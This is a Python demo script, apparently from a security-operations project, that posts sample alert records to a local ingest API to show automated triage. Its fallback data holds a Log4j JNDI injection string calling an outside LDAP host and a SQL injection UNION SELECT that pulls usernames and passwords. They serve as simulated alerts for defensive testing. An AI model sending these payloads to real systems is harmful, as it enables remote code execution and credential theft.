"""Stream sample SecAlertBench (or fallback) payloads to POST /api/ingest for live SOC demos.

Usage:
    backend/.venv/bin/python scripts/simulate_live_attack.py --count 4 --interval 3.0
"""

from __future__ import annotations

import argparse
import json
import time
from pathlib import Path
from typing import Any

import httpx

REPO_ROOT = Path(__file__).resolve().parent.parent
DEFAULT_DATASET_PATH = (
    REPO_ROOT
    / "data"
    / "SecAlertBench"
    / "0x02. Processed SecAlertBench Dataset"
    / "secalertbench.json"
)

FALLBACK_PAYLOADS: list[dict[str, Any]] = [
    {
        "rule_name": "Apache Log4j2 JNDI RCE Attempt",
        "attack_type": "代码执行",
        "method": "POST",
        "proto": "http",
        "uri": "/api/login",
        "sip": "204.215.41.40",
        "dip": "10.0.1.15",
        "dport": "80",
        "sport": "44120",
        "rsp_status": "400",
        "req_body": "${jndi:ldap://185.220.101.47:1389/Exploit}",
        "kill_chain_all": "入侵:0x02000000|漏洞利用:0x02020000",
    },
    {
        "rule_name": "SQL Injection Union Select Probe",
        "attack_type": "SQL注入",
        "method": "GET",
        "proto": "http",
        "uri": "/products?id=1 UNION SELECT username,password FROM users--",
        "sip": "45.133.1.92",
        "dip": "10.0.1.20",
        "dport": "443",
        "sport": "51902",
        "rsp_status": "200",
        "parameter": "id=1 UNION SELECT username,password FROM users--",
        "kill_chain_all": "入侵:0x02000000",
    },
    {
        "rule_name": "Normal Health Check Probe",
        "attack_type": "",
        "method": "GET",
        "proto": "http",
        "uri": "/healthz",
        "sip": "10.24.8.19",
        "dip": "10.0.1.10",
        "dport": "80",
        "sport": "60122",
        "rsp_status": "200",
        "kill_chain_all": "",
    },
]


def _pick_sample_records(dataset_path: Path, count: int) -> list[dict[str, Any]]:
    if not dataset_path.exists():
        return FALLBACK_PAYLOADS[:count]

    with dataset_path.open("r", encoding="utf-8") as f:
        records = json.load(f)

    attacks = [r for r in records if r.get("Label") == "Attack"]
    benign = [r for r in records if r.get("Label") == "Non-Attack"]
    selected: list[dict[str, Any]] = []
    for i in range(count):
        pool = attacks if i % 2 == 0 and attacks else benign
        if pool:
            selected.append(pool[(i * 17) % len(pool)])
    return selected or FALLBACK_PAYLOADS[:count]


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Simulate live attack ingestion to /api/ingest.")
    parser.add_argument("--url", default="http://127.0.0.1:8000/api/ingest", help="Ingest endpoint URL.")
    parser.add_argument("--count", type=int, default=4, help="Number of alerts to stream.")
    parser.add_argument("--interval", type=float, default=3.0, help="Seconds between alerts.")
    return parser.parse_args()


def main() -> None:
    args = parse_args()
    payloads = _pick_sample_records(DEFAULT_DATASET_PATH, args.count)
    print(f"Streaming {len(payloads)} alerts to {args.url} (interval={args.interval}s)...")

    with httpx.Client(timeout=30.0) as client:
        for idx, record in enumerate(payloads, start=1):
            resp = client.post(args.url, json={"payload": record, "auto_triage": True})
            resp.raise_for_status()
            data = resp.json()
            alert = data["alert"]
            triage = data.get("triage") or {}
            soar = data.get("soar_auto_action")
            print(
                f"[{idx}/{len(payloads)}] {alert['alert_id']} | {alert['title'][:55]} | "
                f"verdict={triage.get('verdict')} | soar={soar['status'] if soar else 'none'}"
            )
            if idx < len(payloads) and args.interval > 0:
                time.sleep(args.interval)


if __name__ == "__main__":
    main()

